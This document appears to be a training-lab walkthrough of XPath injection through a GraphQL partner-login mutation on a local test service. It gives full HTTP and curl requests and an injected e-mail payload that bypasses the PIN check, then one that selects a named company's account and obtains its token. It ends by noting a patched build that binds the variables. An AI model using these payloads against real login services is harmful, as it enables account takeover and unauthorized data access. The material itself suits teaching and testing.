# GQL-03 · Partner GraphQL: signing in through a mutation

**Goal:** get a Partner API token for Redwood Health Group (CA-10491) without its PIN.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** GraphQL, `POST http://127.0.0.1:8780/partners/graphql` (introspection off).

1. Sign in to the portal as `jordan.reyes` and open **Developers → GraphQL → Partner API**. Its sample signs in the
   sandbox partner, Fennwick Bakeries. Send it with the arguments as variables:

   ```http
   POST /partners/graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/json

   {"query": "mutation Login($email: String!, $pin: String!) { partnerLogin(email: $email, pin: $pin) { token expires account { number company } } }",
    "variables": {"email": "accounts@fennwick-bakeries.example", "pin": "32571365"}}
   ```

   With curl, save the body as `login.json` and send it:

   ```bash
   curl -s -H 'Content-Type: application/json' --data-binary @login.json http://127.0.0.1:8780/partners/graphql
   ```

   The answer holds `data.partnerLogin.token` and the account `CA-10023`, Fennwick Bakeries Ltd. With the PIN
   `11111111`, `partnerLogin` is `null` and the error is "The e-mail address or PIN is incorrect."
   (`extensions.code` `INVALID_CREDENTIALS`).
2. Keep the wrong PIN and change the e-mail address to `accounts@fennwick-bakeries.example' or 'a'='b`. You get a
   token for Fennwick again: the e-mail address is pasted into a quoted literal of the lookup,

   ```text
   /crm/portal-accounts/account[email='{email}' and api-access/@pin='{pin}' and @status='active']
   ```

   and `and` binds tighter than `or`, so the PIN test now belongs to the `'a'='b'` branch only.
3. `x' or 'a'='a` matches every account. The service requires exactly one match, so that is refused. Name the
   target instead, for example by its company:

   ```http
   POST /partners/graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/json

   {"query": "mutation Login($email: String!, $pin: String!) { partnerLogin(email: $email, pin: $pin) { token account { number company } } }",
    "variables": {"email": "x' or company='Redwood Health Group' or 'a'='b", "pin": "0"}}
   ```

   The predicate reads `email='x' or company='Redwood Health Group' or ('a'='b' and …)`, which only Redwood's
   account matches. `partnerLogin.account` is `CA-10491`, Redwood Health Group. The lab is solved.
4. Use the token: send `{"query": "{ account { number company email } }"}` with `Authorization: Bearer <token>`.
5. The patched build binds `$email` and `$pin`: the same mutation gets `INVALID_CREDENTIALS`.
